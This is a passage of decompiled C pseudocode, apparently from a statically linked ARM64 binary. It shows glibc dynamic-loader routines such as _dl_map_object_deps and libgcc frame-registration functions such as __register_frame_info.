  local_40 = param_3;
  local_30 = param_4;
  local_20 = param_5;
  local_18 = param_6;
  uStack_10 = param_7;
  uVar1 = _dl_catch_exception(auStack_68,dl_open_worker,&local_50);
  _dl_unload_cache();
  if (-1 < local_30) {
    *(undefined4 *)(PTR__dl_ns_0049ffe0 + local_30 * 0xa8 + 0x1c) = local_28;
  }
  if (local_60 == 0) {
    lVar2 = _dl_debug_update();
    if (*(int *)(lVar2 + 0x18) == 0) {
      pthread_mutex_unlock((pthread_mutex_t *)PTR__dl_load_lock_0049fef0);
      return local_38;
    }
    __libc_assert_fail("r_state == RT_CONSISTENT","dl-open.c",0x39a,"_dl_open");
  }
  if ((local_24 & 1) == 0) {
    *(undefined8 *)(PTR__dl_ns_0049ffe0 + local_30 * 0xa8 + 0x20) = 0;
  }
  if (local_38 != 0) {
    _dl_close_worker(local_38,1);
  }
  pthread_mutex_unlock((pthread_mutex_t *)PTR__dl_load_lock_0049fef0);
  _dl_signal_exception(uVar1,auStack_68,0);
}

// ---- _dl_map_object_deps @ 00458980 ----

void _dl_map_object_deps(long *param_1,long param_2,uint param_3,int param_4,undefined4 param_5)

{
  long *plVar1;
  undefined8 uVar2;
  uint uVar3;
  int iVar4;
  ushort uVar5;
  int *piVar6;
  undefined *puVar7;
  undefined *puVar8;
  undefined *puVar9;
  undefined1 *puVar10;
  undefined1 *puVar12;
  undefined1 *puVar13;
  undefined1 *puVar14;
  int iVar15;
  int iVar16;
  ulong uVar17;
  undefined8 *puVar18;
  long lVar19;
  char *pcVar20;
  long *plVar21;
  long lVar22;
  long lVar23;
  undefined8 uVar24;
  int *piVar25;
  int *piVar26;
  long *plVar27;
  uint *puVar28;
  char *pcVar29;
  undefined4 *puVar30;
  long lVar31;
  uint *puVar32;
  undefined1 *puVar33;
  ulong *puVar34;
  ulong uVar35;
  ulong uVar36;
  ulong uVar37;
  uint uVar38;
  long *plVar39;
  ulong uVar40;
  uint uVar41;
  undefined1 *puVar42;
  int *piVar43;
  uint *puVar44;
  int *local_498;
  int *local_488;
  int *local_468;
  long local_458;
  undefined1 auStack_450 [8];
  long local_448;
  long *local_438;
  int local_430;
  undefined4 local_42c;
  long local_428;
  char *local_420;
  long local_418;
  undefined1 *local_410;
  undefined8 uStack_408;
  undefined1 local_400 [1024];
  undefined1 *puVar11;
  
  lVar22 = -((ulong)(param_3 + 2) * 0x18 + 0xf & 0x3ffffffff0);
  puVar12 = &stack0xfffffffffffffae0 + lVar22;
  local_488 = (int *)(&stack0xfffffffffffffae0 + lVar22);
  puVar33 = &stack0xfffffffffffffae0 + lVar22;
  local_468 = (int *)(&stack0xfffffffffffffae0 + lVar22);
  *(undefined4 *)(&stack0xfffffffffffffae0 + lVar22) = 0;
  *(long **)(&stack0xfffffffffffffae8 + lVar22) = param_1;
  *(undefined1 **)(&stack0xfffffffffffffaf0 + lVar22) = &stack0xfffffffffffffaf8 + lVar22;
  *(ushort *)((long)param_1 + 0x364) =
       *(ushort *)((long)param_1 + 0x364) & 0xff00 |
       *(ushort *)((long)param_1 + 0x364) & 0x3f | 0x40;
  if (param_3 == 0) {
    iVar15 = 1;
    plVar39 = param_1;
  }
  else {
    uVar17 = 0;
    puVar30 = (undefined4 *)(&stack0xfffffffffffffaf8 + lVar22);
    do {
      iVar15 = (int)uVar17;
      *puVar30 = 0;
      lVar31 = *(long *)(param_2 + uVar17 * 8);
      uVar17 = uVar17 + 1;
      *(long *)(puVar30 + 2) = lVar31;
      *(undefined1 **)(puVar30 + 4) = &stack0xfffffffffffffae0 + (ulong)(iVar15 + 2) * 0x18 + lVar22
      ;
      *(ushort *)(lVar31 + 0x364) =
           *(ushort *)(lVar31 + 0x364) & 0xff00 | *(ushort *)(lVar31 + 0x364) & 0x3f | 0x40;
      puVar30 = puVar30 + 6;
    } while (uVar17 != param_3);
    local_468 = (int *)(&stack0xfffffffffffffae0 + (ulong)param_3 * 0x18 + lVar22);
    iVar15 = param_3 + 1;
    plVar39 = *(long **)(&stack0xfffffffffffffae8 + lVar22);
  }
  puVar8 = PTR__dl_debug_mask_0049fc18;
  lVar31 = tpidr_el0;
  iVar4 = *(int *)(lVar31 + 0x28);
  *(undefined4 *)(lVar31 + 0x28) = 0;
  puVar9 = PTR___libc_enable_secure_0049fcd0;
  puVar7 = PTR__dl_platformlen_0049fbf0;
  uStack_408 = 0x400;
  local_410 = local_400;
  local_468[4] = 0;
  local_468[5] = 0;
  puVar42 = (undefined1 *)plVar39[0x61];
  *(undefined4 *)(&stack0xfffffffffffffae0 + lVar22) = 1;
  puVar14 = &stack0xfffffffffffffae0 + lVar22;
  piVar43 = (int *)(&stack0xfffffffffffffae0 + lVar22);
  if (puVar42 == (undefined1 *)0x0) goto LAB_00458b50;
  do {
    puVar42 = (undefined1 *)0x0;
LAB_00458aac:
    if (((plVar39[9] != 0) || (plVar39[0x46] != 0)) || (uVar41 = 0, plVar39[0x44] != 0)) {
      local_458 = *(long *)(plVar39[0xd] + 8);
      if ((*(byte *)((long)plVar39 + 0x366) >> 5 & 1) != 0) {
        local_458 = local_458 + *plVar39;
      }
      puVar34 = (ulong *)plVar39[2];
      uVar17 = 0;
      uVar41 = 0;
      uVar40 = *puVar34;
      local_428 = local_458;
      local_438 = plVar39;
      local_430 = param_4;
      local_42c = param_5;
      if (uVar40 != 0) {
        piVar43 = local_488;
        piVar6 = local_468;
        do {
          local_498 = piVar43;
          local_468 = piVar6;
          if (uVar40 == 1) {
            pcVar29 = (char *)(local_458 + puVar34[1]);
            lVar22 = _dl_dst_count(pcVar29);
            pcVar20 = pcVar29;
            if (lVar22 != 0) {
              if (*(int *)puVar9 != 0) {
LAB_004594e0:
                _dl_signal_error(0,pcVar29,0,"DST not allowed in SUID/SGID programs");
              }
              lVar19 = thunk_FUN_00400290(pcVar29);
              lVar23 = plVar39[0x72];
              if (lVar23 == 0) {
                if (*(char *)plVar39[1] != '\0') {
                  __libc_assert_fail("(l)->l_name[0] == \'\\0\' || is_rtld_link_map (l)","dl-deps.c"
                                     ,0xe4,"_dl_map_object_deps");
                }
                lVar23 = _dl_get_origin();
                plVar39[0x72] = lVar23;
                if (0xfffffffffffffffd < lVar23 - 1U) goto LAB_00458e14;
                uVar40 = thunk_FUN_00400290();
              }
              else if (lVar23 == -1) {
LAB_00458e14:
                uVar40 = 0;
              }
              else {
                uVar40 = thunk_FUN_00400290(lVar23);
              }
              uVar35 = *(ulong *)puVar7;
              if (uVar35 < 0x15) {
                uVar35 = 0x15;
              }
              if (uVar35 < uVar40) {
                uVar35 = uVar40;
              }
              lVar22 = -(lVar19 + (uVar35 - 4) * lVar22 + 0xf & 0xfffffffffffffff0);
              puVar10 = puVar12 + lVar22;
              puVar11 = puVar12 + lVar22;
              pcVar20 = (char *)_dl_dst_substitute(plVar39,pcVar29,(long)puVar12 + lVar22);
              puVar12 = puVar12 + lVar22;
              if (*pcVar20 == '\0') {
                puVar12 = puVar10;
                if ((*(uint *)puVar8 & 1) != 0) {
                  _dl_debug_printf("cannot load auxiliary `%s\' because of empty dynamic string token substitution\n"
                                   ,pcVar29);
                  puVar12 = puVar11;
                }
                goto LAB_00458cf8;
              }
            }
            local_420 = pcVar20;
            iVar16 = _dl_catch_exception(auStack_450,openaux,&local_438);
            lVar22 = local_418;
            if (local_448 != 0) {
LAB_00458e78:
              if (iVar16 == 0) {
                iVar16 = -1;
              }
              goto LAB_00458e7c;
            }
            puVar14 = puVar12;
            if ((*(ushort *)(local_418 + 0x364) & 0xc0) == 0) {
              puVar14 = puVar12 + -0x20;
              local_468 = (int *)(puVar12 + -0x20);
              iVar15 = iVar15 + 1;
              *(long *)(puVar12 + -0x18) = local_418;
              *(undefined8 *)(puVar12 + -0x10) = 0;
              *(undefined4 *)(puVar12 + -0x20) = 0;
              *(undefined1 **)(piVar6 + 4) = puVar12 + -0x20;
              *(ushort *)(lVar22 + 0x364) =
                   *(ushort *)(lVar22 + 0x364) & 0xff00 | *(ushort *)(lVar22 + 0x364) & 0x3f | 0x40;
            }
            puVar12 = puVar14;
            if (puVar42 != (undefined1 *)0x0) {
              *(long *)(puVar42 + uVar17 * 8) = lVar22;
              uVar17 = (ulong)((int)uVar17 + 1);
            }
          }
          else if ((uVar40 & 0xfffffffffffffffd) == 0x7ffffffd) {
            pcVar29 = (char *)(local_458 + puVar34[1]);
            lVar22 = _dl_dst_count(pcVar29);
            puVar14 = puVar12;
            pcVar20 = pcVar29;
            if (lVar22 != 0) {
              if (*(int *)PTR___libc_enable_secure_0049fcd0 != 0) goto LAB_004594e0;
              lVar19 = thunk_FUN_00400290(pcVar29);
              lVar23 = plVar39[0x72];
              if (lVar23 == 0) {
                if (*(char *)plVar39[1] != '\0') {
                  __libc_assert_fail("(l)->l_name[0] == \'\\0\' || is_rtld_link_map (l)","dl-deps.c"
                                     ,0x10f,"_dl_map_object_deps");
                }
                lVar23 = _dl_get_origin();
                plVar39[0x72] = lVar23;
                if (0xfffffffffffffffd < lVar23 - 1U) goto LAB_00459394;
                uVar40 = thunk_FUN_00400290();
              }
              else if (lVar23 == -1) {
LAB_00459394:
                uVar40 = 0;
              }
              else {
                uVar40 = thunk_FUN_00400290(lVar23);
              }
              uVar35 = *(ulong *)PTR__dl_platformlen_0049fbf0;
              if (uVar35 < 0x15) {
                uVar35 = 0x15;
              }
              if (uVar35 < uVar40) {
                uVar35 = uVar40;
              }
              lVar22 = -(lVar19 + (uVar35 - 4) * lVar22 + 0xf & 0xfffffffffffffff0);
              puVar14 = puVar12 + lVar22;
              puVar13 = puVar12 + lVar22;
              pcVar20 = (char *)_dl_dst_substitute(plVar39,pcVar29,(long)puVar12 + lVar22);
              if (*pcVar20 == '\0') {
                if (*puVar34 == 0x7ffffffd) {
                  _dl_signal_error(0,pcVar29,0,"empty dynamic string token substitution");
                }
                puVar12 = puVar12 + lVar22;
                if ((*(uint *)PTR__dl_debug_mask_0049fc18 & 1) != 0) {
                  _dl_debug_printf("cannot load auxiliary `%s\' because of empty dynamic string token substitution\n"
                                   ,pcVar29);
                  puVar12 = puVar13;
                }
                goto LAB_00458cf8;
              }
            }
            local_420 = pcVar20;
            if ((*(uint *)PTR__dl_debug_mask_0049fc18 & 1) != 0) {
              pcVar29 = (char *)plVar39[1];
              if (*(char *)plVar39[1] == '\0') {
                pcVar29 = "<main program>";
                if ((char *)**(undefined8 **)PTR__dl_argv_0049fd58 != (char *)0x0) {
                  pcVar29 = (char *)**(undefined8 **)PTR__dl_argv_0049fd58;
                }
              }
              _dl_debug_printf("load auxiliary object=%s requested by file=%s\n",pcVar20,pcVar29);
            }
            iVar16 = _dl_catch_exception(auStack_450,openaux,&local_438);
            lVar22 = local_418;
            if (local_448 == 0) {
              puVar12 = puVar14 + -0x20;
              local_498 = (int *)(puVar14 + -0x20);
              local_468 = (int *)(puVar14 + -0x20);
              uVar2 = *(undefined8 *)(piVar43 + 2);
              uVar24 = *(undefined8 *)(piVar43 + 4);
              *(undefined8 *)(puVar14 + -0x20) = *(undefined8 *)piVar43;
              *(undefined8 *)(puVar14 + -0x18) = uVar2;
              *(undefined8 *)(puVar14 + -0x10) = uVar24;
              *piVar43 = 0;
              *(long *)(piVar43 + 2) = lVar22;
              if (puVar42 != (undefined1 *)0x0) {
                *(long *)(puVar42 + uVar17 * 8) = lVar22;
                uVar17 = (ulong)((int)uVar17 + 1);
                lVar22 = local_418;
              }
              piVar26 = (int *)(puVar14 + -0x20);
              if ((*(ushort *)(lVar22 + 0x364) & 0xc0) == 0) {
                *(undefined1 **)(piVar43 + 4) = puVar14 + -0x20;
                iVar15 = iVar15 + 1;
                lVar19 = *(long *)(lVar22 + 0x20);
                *(ushort *)(lVar22 + 0x364) =
                     *(ushort *)(lVar22 + 0x364) & 0xff00 |
                     *(ushort *)(lVar22 + 0x364) & 0x3f | 0x40;
              }
              else {
                do {
                  piVar25 = piVar26;
                  piVar26 = *(int **)(piVar25 + 4);
                  if (piVar26 == (int *)0x0) {
                    uVar2 = *(undefined8 *)(puVar14 + -0x18);
                    uVar24 = *(undefined8 *)(puVar14 + -0x10);
                    *(undefined8 *)piVar43 = *(undefined8 *)(puVar14 + -0x20);
                    *(undefined8 *)(piVar43 + 2) = uVar2;
                    *(undefined8 *)(piVar43 + 4) = uVar24;
                    puVar12 = puVar14 + -0x20;
                    local_498 = piVar43;
                    local_468 = piVar6;
                    goto LAB_00458cf8;
                  }
                } while (*(long *)(piVar26 + 2) != lVar22);
                *(undefined1 **)(piVar43 + 4) = puVar14 + -0x20;
                lVar19 = *(long *)(lVar22 + 0x20);
                piVar26 = *(int **)(piVar25 + 4);
                *(undefined8 *)(piVar25 + 4) = *(undefined8 *)(piVar26 + 4);
                if (piVar26 == piVar6) {
                  piVar6 = piVar25;
                }
              }
              if (lVar19 != 0) {
                *(undefined8 *)(lVar19 + 0x18) = *(undefined8 *)(lVar22 + 0x18);
              }
              if (*(long *)(lVar22 + 0x18) != 0) {
                *(long *)(*(long *)(lVar22 + 0x18) + 0x20) = lVar19;
              }
              lVar19 = *(long *)(puVar14 + -0x18);
              *(undefined8 *)(lVar22 + 0x20) = *(undefined8 *)(lVar19 + 0x20);
              *(long *)(lVar19 + 0x20) = lVar22;
              if (*(long *)(lVar22 + 0x20) != 0) {
                *(long *)(*(long *)(lVar22 + 0x20) + 0x18) = lVar22;
              }
              *(long *)(lVar22 + 0x18) = lVar19;
              if (piVar6 != piVar43) {
                puVar12 = puVar14 + -0x20;
                local_498 = (int *)(puVar14 + -0x20);
                local_468 = piVar6;
              }
            }
            else {
              if (*puVar34 != 0x7ffffffd) goto LAB_00458e78;
              _dl_exception_free(auStack_450);
              puVar12 = puVar14;
            }
          }
LAB_00458cf8:
          uVar41 = (uint)uVar17;
          puVar34 = puVar34 + 2;
          uVar40 = *puVar34;
          piVar43 = local_498;
          piVar6 = local_468;
        } while (uVar40 != 0);
      }
    }
    if (puVar42 != (undefined1 *)0x0) {
      *(undefined8 *)(puVar42 + (ulong)uVar41 * 8) = 0;
      puVar18 = (undefined8 *)malloc((ulong)((uVar41 + 1) * 2 + 1) << 3);
      if (puVar18 == (undefined8 *)0x0) {
        if (local_410 != local_400) {
          free(local_410);
        }
        _dl_signal_error(0xc,param_1[1],0,"cannot allocate dependency list");
      }
      *puVar18 = plVar39;
      lVar22 = (ulong)(uVar41 + 1) << 3;
      thunk_FUN_00400290(puVar18 + 1,puVar42,lVar22);
      thunk_FUN_00400290(puVar18 + (uVar41 + 2),puVar18,lVar22);
      DataMemoryBarrier(2,3);
      plVar39[0x81] = (long)puVar18;
      *(byte *)((long)plVar39 + 0x366) = *(byte *)((long)plVar39 + 0x366) | 0x10;
    }
    if (*local_488 != 0) {
      while (local_488 = *(int **)(local_488 + 4), local_488 != (int *)0x0) {
        if (*local_488 == 0) goto LAB_00458b34;
      }
      iVar16 = 0;
LAB_00458e7c:
      if (local_410 != local_400) {
        free(local_410);
      }
      if (*(int *)(lVar31 + 0x28) == 0 && iVar4 != 0) {
        *(int *)(lVar31 + 0x28) = iVar4;
      }
      local_468 = (int *)param_1[0x81];
      if (local_468 != (int *)0x0) {
        if ((*(ushort *)((long)param_1 + 0x364) & 3) == 2) {
          if (param_1[0x61] != 0) {
            __libc_assert_fail("map->l_searchlist.r_list == NULL","dl-deps.c",0x1c8,
                               "_dl_map_object_deps");
          }
        }
        else {
          local_468 = (int *)0x0;
        }
      }
      plVar39 = (long *)malloc((ulong)(iVar15 * 2 + 1) << 3);
      if (plVar39 == (long *)0x0) {
        _dl_signal_error(0xc,param_1[1],0,"cannot allocate symbol search list");
      }
      uVar17 = 0;
      uVar40 = 0xffffffff;
      *(int *)(param_1 + 0x62) = iVar15;
      plVar1 = plVar39 + (iVar15 + 1);
      param_1[0x61] = (long)plVar1;
      goto LAB_00458f08;
    }
LAB_00458b34:
    plVar39 = *(long **)(local_488 + 2);
    puVar42 = (undefined1 *)plVar39[0x61];
    *local_488 = 1;
    puVar14 = puVar12;
    piVar43 = local_488;
  } while (puVar42 != (undefined1 *)0x0);
LAB_00458b50:
  local_488 = piVar43;
  puVar12 = puVar14;
  if (((plVar39[0x81] == 0 && param_1 != plVar39) && (*(short *)((long)plVar39 + 0x302) != 0)) &&
     (uVar17 = __libc_scratch_buffer_set_array_size(&local_410,*(short *)((long)plVar39 + 0x302),8),
     puVar42 = local_410, (uVar17 & 1) == 0)) {
    _dl_signal_error(0xc,param_1[1],0,"cannot allocate dependency buffer");
  }
  goto LAB_00458aac;
LAB_00458f08:
  do {
    plVar27 = *(long **)(puVar33 + 8);
    if (param_4 != 0) {
      while( true ) {
        if ((*(ushort *)((long)plVar27 + 0x364) >> 0xe & 1) == 0) goto LAB_00458f14;
        *(int *)(param_1 + 0x62) = (int)param_1[0x62] + -1;
        *(ushort *)((long)plVar27 + 0x364) = *(ushort *)((long)plVar27 + 0x364) & 0xff3f;
        puVar33 = *(undefined1 **)(puVar33 + 0x10);
        if (puVar33 == (undefined1 *)0x0) break;
        plVar27 = *(long **)(puVar33 + 8);
      }
      break;
    }
LAB_00458f14:
    plVar1[uVar17] = (long)plVar27;
    uVar41 = (uint)uVar40;
    if (param_1 == plVar27) {
      uVar41 = (uint)uVar17;
    }
    uVar40 = (ulong)uVar41;
    uVar17 = (ulong)((uint)uVar17 + 1);
    *(ushort *)((long)plVar27 + 0x364) = *(ushort *)((long)plVar27 + 0x364) & 0xff3f;
    puVar33 = *(undefined1 **)(puVar33 + 0x10);
  } while (puVar33 != (undefined1 *)0x0);
  puVar32 = (uint *)param_1[0x82];
  uVar41 = (uint)uVar17;
  if (puVar32 == (uint *)0x0) {
    piVar43 = (int *)0x0;
  }
  else {
    if (uVar41 == 0) {
      *(ushort *)((long)param_1 + 0x364) = *(ushort *)((long)param_1 + 0x364) & 0xff3f;
      uVar38 = *puVar32;
      if (uVar38 == 0) goto LAB_00459408;
LAB_00458f80:
      puVar44 = puVar32 + 2;
      piVar43 = (int *)0x0;
      uVar35 = 0;
      do {
        while( true ) {
          iVar15 = (int)uVar35;
          if ((*(ushort *)(*(long *)(puVar44 + uVar35 * 2) + 0x364) & 0xc0) == 0) break;
          piVar43 = (int *)malloc(((ulong)*(uint *)(param_1 + 0x83) + 1) * 8);
          if (piVar43 != (int *)0x0) {
            thunk_FUN_00400290(piVar43 + 2,puVar44,uVar35 * 8);
            uVar38 = iVar15 + 1;
            uVar3 = *puVar32;
            if (uVar38 < uVar3) {
              puVar28 = puVar44 + (ulong)uVar38 * 2;
              uVar36 = uVar35;
              do {
                uVar37 = uVar36;
                if ((*(ushort *)(*(long *)puVar28 + 0x364) & 0xc0) == 0) {
                  uVar37 = (ulong)((int)uVar36 + 1);
                  *(long *)(piVar43 + uVar36 * 2 + 2) = *(long *)puVar28;
                }
                puVar28 = puVar28 + 2;
                uVar36 = uVar37;
              } while (puVar32 + (((uVar3 - 2) - iVar15) + uVar35) * 2 + 6 != puVar28);
              *piVar43 = (int)uVar37;
              uVar35 = (ulong)uVar3;
            }
            else {
              uVar35 = (ulong)uVar38;
              *piVar43 = iVar15;
            }
          }
          uVar38 = *puVar32;
          uVar3 = (int)uVar35 + 1;
          uVar35 = (ulong)uVar3;
          if (uVar38 <= uVar3) goto LAB_00459060;
        }
        uVar35 = (ulong)(iVar15 + 1U);
      } while (iVar15 + 1U < uVar38);
LAB_00459060:
      plVar27 = plVar1;
      if (uVar41 == 0) goto LAB_00459408;
    }
    else {
      plVar27 = plVar1;
      do {
        plVar21 = plVar27 + 1;
        uVar5 = *(ushort *)(*plVar27 + 0x364);
        *(ushort *)(*plVar27 + 0x364) = uVar5 & 0xff00 | uVar5 & 0x3f | 0x40;
        plVar27 = plVar21;
      } while (plVar1 + uVar17 != plVar21);
      *(ushort *)((long)param_1 + 0x364) = *(ushort *)((long)param_1 + 0x364) & 0xff3f;
      uVar38 = *puVar32;
      if (uVar38 != 0) goto LAB_00458f80;
      piVar43 = (int *)0x0;
      plVar27 = plVar1;
    }
    do {
      plVar21 = plVar27 + 1;
      *(ushort *)(*plVar27 + 0x364) = *(ushort *)(*plVar27 + 0x364) & 0xff3f;
      plVar27 = plVar21;
    } while (plVar1 + uVar17 != plVar21);
  }
  uVar38 = (uint)uVar40;
  if (uVar38 < uVar41) {
    if (uVar38 == 0) {
      thunk_FUN_00400290(plVar39,plVar1,uVar17 * 8);
    }
    else {
      lVar22 = 0;
      *plVar39 = plVar1[uVar40];
      do {
        *(undefined8 *)((long)plVar39 + lVar22 + 8) = *(undefined8 *)((long)plVar1 + lVar22);
        lVar22 = lVar22 + 8;
      } while (uVar40 * 8 != lVar22);
      uVar3 = uVar38 + 1;
      if (uVar3 < uVar41) {
        lVar22 = (ulong)uVar3 << 3;
        do {
          *(undefined8 *)((long)plVar39 + lVar22) = *(undefined8 *)((long)plVar1 + lVar22);
          lVar22 = lVar22 + 8;
        } while (((ulong)((uVar41 - 2) - uVar38) + (ulong)uVar3 + 1) * 8 - lVar22 != 0);
      }
    }
    _dl_sort_maps(plVar39,uVar17,
                  *(long *)(PTR__dl_ns_0049ffe0 + *(long *)(*plVar39 + 0x30) * 0xa8 + 0x20) !=
                  *plVar39,0);
    plVar39[uVar17] = 0;
    DataMemoryBarrier(2,3);
    param_1[0x81] = (long)plVar39;
    *(byte *)((long)param_1 + 0x366) = *(byte *)((long)param_1 + 0x366) | 0x10;
    if (piVar43 != (int *)0x0) {
      DataMemoryBarrier(2,3);
      lVar22 = param_1[0x82];
      param_1[0x82] = (long)piVar43;
      _dl_scope_free(lVar22);
    }
    if (local_468 != (int *)0x0) {
      _dl_scope_free();
    }
    if (iVar16 == 0) {
      return;
    }
    if (iVar16 == -1) {
      iVar16 = 0;
    }
    _dl_signal_exception(iVar16,auStack_450,0);
  }
LAB_00459408:
  __libc_assert_fail("map_index < nlist","dl-deps.c",0x214,"_dl_map_object_deps");
}

// ---- btree_handle_root_split.part.0 @ 0045e4c0 ----

void btree_handle_root_split_part_0(undefined8 param_1,long *param_2,long *param_3)

{
  undefined8 uVar1;
  long lVar2;
  long lVar3;
  undefined8 uVar4;
  undefined8 uVar5;
  undefined8 uVar6;
  undefined8 uVar7;
  undefined8 uVar8;
  undefined8 uVar9;
  undefined8 uVar10;
  undefined8 uVar11;
  undefined8 uVar12;
  undefined8 uVar13;
  undefined8 uVar14;
  undefined8 uVar15;
  
  lVar2 = btree_allocate_node(param_1,*(int *)(*param_2 + 0xc) == 0);
  uVar1 = DAT_00469948;
  lVar3 = *param_2;
  uVar5 = *(undefined8 *)(lVar3 + 0x18);
  uVar4 = *(undefined8 *)(lVar3 + 0x10);
  uVar9 = *(undefined8 *)(lVar3 + 0x28);
  uVar8 = *(undefined8 *)(lVar3 + 0x20);
  uVar7 = *(undefined8 *)(lVar3 + 0x38);
  uVar6 = *(undefined8 *)(lVar3 + 0x30);
  uVar13 = *(undefined8 *)(lVar3 + 0x48);
  uVar12 = *(undefined8 *)(lVar3 + 0x40);
  uVar11 = *(undefined8 *)(lVar3 + 0x58);
  uVar10 = *(undefined8 *)(lVar3 + 0x50);
  uVar15 = *(undefined8 *)(lVar3 + 0x68);
  uVar14 = *(undefined8 *)(lVar3 + 0x60);
  *(undefined4 *)(lVar2 + 8) = *(undefined4 *)(lVar3 + 8);
  *(undefined8 *)(lVar2 + 0x18) = uVar5;
  *(undefined8 *)(lVar2 + 0x10) = uVar4;
  *(undefined8 *)(lVar2 + 0x28) = uVar9;
  *(undefined8 *)(lVar2 + 0x20) = uVar8;
  *(undefined8 *)(lVar2 + 0x38) = uVar7;
  *(undefined8 *)(lVar2 + 0x30) = uVar6;
  *(undefined8 *)(lVar2 + 0x48) = uVar13;
  *(undefined8 *)(lVar2 + 0x40) = uVar12;
  *(undefined8 *)(lVar2 + 0x58) = uVar11;
  *(undefined8 *)(lVar2 + 0x50) = uVar10;
  *(undefined8 *)(lVar2 + 0x68) = uVar15;
  *(undefined8 *)(lVar2 + 0x60) = uVar14;
  uVar14 = *(undefined8 *)(lVar3 + 0xb0);
  uVar13 = *(undefined8 *)(lVar3 + 200);
  uVar12 = *(undefined8 *)(lVar3 + 0xc0);
  uVar11 = *(undefined8 *)(lVar3 + 0x98);
  uVar10 = *(undefined8 *)(lVar3 + 0x90);
  uVar9 = *(undefined8 *)(lVar3 + 0xa8);
  uVar8 = *(undefined8 *)(lVar3 + 0xa0);
  uVar7 = *(undefined8 *)(lVar3 + 0x78);
  uVar6 = *(undefined8 *)(lVar3 + 0x70);
  uVar5 = *(undefined8 *)(lVar3 + 0x88);
  uVar4 = *(undefined8 *)(lVar3 + 0x80);
  *(undefined8 *)(lVar2 + 0xb8) = *(undefined8 *)(lVar3 + 0xb8);
  *(undefined8 *)(lVar2 + 0xb0) = uVar14;
  *(undefined8 *)(lVar2 + 200) = uVar13;
  *(undefined8 *)(lVar2 + 0xc0) = uVar12;
  *(undefined8 *)(lVar2 + 0x98) = uVar11;
  *(undefined8 *)(lVar2 + 0x90) = uVar10;
  *(undefined8 *)(lVar2 + 0xa8) = uVar9;
  *(undefined8 *)(lVar2 + 0xa0) = uVar8;
  *(undefined8 *)(lVar2 + 0x78) = uVar7;
  *(undefined8 *)(lVar2 + 0x70) = uVar6;
  *(undefined8 *)(lVar2 + 0x88) = uVar5;
  *(undefined8 *)(lVar2 + 0x80) = uVar4;
  uVar6 = *(undefined8 *)(lVar3 + 0xd0);
  uVar5 = *(undefined8 *)(lVar3 + 0xe8);
  uVar4 = *(undefined8 *)(lVar3 + 0xe0);
  uVar8 = *(undefined8 *)(lVar3 + 0xf8);
  uVar7 = *(undefined8 *)(lVar3 + 0xf0);
  *(undefined8 *)(lVar2 + 0xd8) = *(undefined8 *)(lVar3 + 0xd8);
  *(undefined8 *)(lVar2 + 0xd0) = uVar6;
  *(undefined8 *)(lVar2 + 0xe8) = uVar5;
  *(undefined8 *)(lVar2 + 0xe0) = uVar4;
  *(undefined8 *)(lVar2 + 0xf8) = uVar8;
  *(undefined8 *)(lVar2 + 0xf0) = uVar7;
  *(undefined8 *)(lVar3 + 8) = uVar1;
  *(undefined8 *)(lVar3 + 0x10) = 0xffffffffffffffff;
  *(long *)(lVar3 + 0x18) = lVar2;
  *param_3 = lVar3;
  *param_2 = lVar2;
  return;
}

// ---- __deregister_frame_info_bases.part.0 @ 0045f744 ----

long __deregister_frame_info_bases_part_0(undefined8 param_1)

{
  uint uVar1;
  long lVar2;
  long local_10;
  long lStack_8;
  
  lVar2 = btree_remove(registered_objects,param_1);
  if (lVar2 == 0) {
    if ((in_shutdown & 1) == 0) {
      abort();
    }
  }
  else {
    get_pc_range(lVar2,&local_10);
    if (local_10 == lStack_8) {
      uVar1 = *(uint *)(lVar2 + 0x20);
    }
    else {
      btree_remove(&registered_frames);
      uVar1 = *(uint *)(lVar2 + 0x20);
    }
    if ((uVar1 & 1) != 0) {
      free(*(void **)(lVar2 + 0x18));
      return lVar2;
    }
  }
  return lVar2;
}

// ---- __register_frame_info_bases @ 0045ff24 ----

void __register_frame_info_bases
               (int *param_1,undefined8 *param_2,undefined8 param_3,undefined8 param_4)

{
  long local_10;
  long lStack_8;
  
  if (param_1 == (int *)0x0) {
    return;
  }
  if (*param_1 == 0) {
    return;
  }
  *param_2 = 0xffffffffffffffff;
  param_2[1] = param_3;
  param_2[2] = param_4;
  param_2[3] = param_1;
  param_2[4] = 0x7f8;
  btree_insert_isra_0(registered_objects,param_1,1,param_2);
  get_pc_range(param_2,&local_10);
  btree_insert_isra_0(&registered_frames,local_10,lStack_8 - local_10,param_2);
  return;
}

// ---- __register_frame_info @ 0045ffc0 ----
void __register_frame_info(int *param_1,undefined8 *param_2)

{
  undefined8 uVar1;
  undefined8 uVar2;
  long local_10;
  long lStack_8;
  
  if (param_1 == (int *)0x0) {
    return;
  }
  if (*param_1 == 0) {
    return;
  }
  param_2[2] = 0;
  param_2[3] = param_1;
  uVar2 = _UNK_00469af8;
  uVar1 = _DAT_00469af0;
  param_2[4] = 0x7f8;
  *param_2 = uVar1;
  param_2[1] = uVar2;
  btree_insert_isra_0(registered_objects,param_1,1,param_2);
  get_pc_range(param_2,&local_10);
  btree_insert_isra_0(&registered_frames,local_10,lStack_8 - local_10,param_2);
  return;
}

// ---- __register_frame @ 00460060 ----
void __register_frame(int *param_1)

{
  undefined8 uVar1;
  undefined8 uVar2;
  undefined8 *puVar3;
  long local_10;
  long lStack_8;
  
  if (*param_1 == 0) {
    return;
  }
  puVar3 = (undefined8 *)malloc(0x30);
  uVar2 = _UNK_00469af8;
  uVar1 = _DAT_00469af0;
  puVar3[2] = 0;
  puVar3[3] = param_1;
  puVar3[4] = 0x7f8;
  *puVar3 = uVar1;
  puVar3[1] = uVar2;
  btree_insert_isra_0(registered_objects,param_1,1,puVar3);
  get_pc_range(puVar3,&local_10);
  btree_insert_isra_0(&registered_frames,local_10,lStack_8 - local_10,puVar3);
  return;
}

// ---- __register_frame_info_table_bases @ 00460100 ----

void __register_frame_info_table_bases
               (undefined8 param_1,undefined8 *param_2,undefined8 param_3,undefined8 param_4)

{
  long local_10;
  long lStack_8;
  
  *param_2 = 0xffffffffffffffff;
  param_2[1] = param_3;
  param_2[2] = param_4;
  param_2[3] = param_1;
  param_2[4] = 0x7fa;
  btree_insert_isra_0(registered_objects,param_1,1,param_2);
  get_pc_range(param_2,&local_10);
  btree_insert_isra_0(&registered_frames,local_10,lStack_8 - local_10,param_2);
  return;
}

// ---- __register_frame_info_table @ 00460170 ----
void __register_frame_info_table(undefined8 param_1,undefined8 *param_2)

{
  undefined8 uVar1;
  undefined8 uVar2;
  long local_10;
  long lStack_8;
  
  param_2[2] = 0;
  param_2[3] = param_1;
  uVar2 = _UNK_00469af8;
  uVar1 = _DAT_00469af0;
  param_2[4] = 0x7fa;
